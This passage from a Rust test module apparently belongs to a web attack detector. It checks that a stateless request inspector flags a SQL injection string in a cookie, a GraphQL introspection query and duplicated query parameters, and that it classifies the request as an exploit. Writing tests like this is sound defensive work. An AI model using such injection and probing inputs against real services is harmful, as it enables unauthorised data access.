                "benign multi-IP NAT traffic must not flag: {v:?}"
            );
        }
    }

    #[test]
    fn stateless_request_inspector_combines_all_detectors() {
        let headers = [("Cookie", "id=1' or 1=1--")];
        let body = r#"{"query": "{ __schema { types { name } } }"}"#;
        let findings = inspect_request_stateless(
            "/graphql?id=1&id=2",
            &headers,
            body,
            &GraphqlLimits::default(),
        );
        let tags: HashSet<&str> = findings.iter().map(|f| f.tag.as_str()).collect();
        assert!(tags.contains("cookie-sqli"));
        assert!(tags.contains("graphql-introspection"));
        assert!(tags.contains("hpp-sensitive-duplicate"));
        assert_eq!(classify_stage(&findings), AttackStage::Exploit);
    }
}
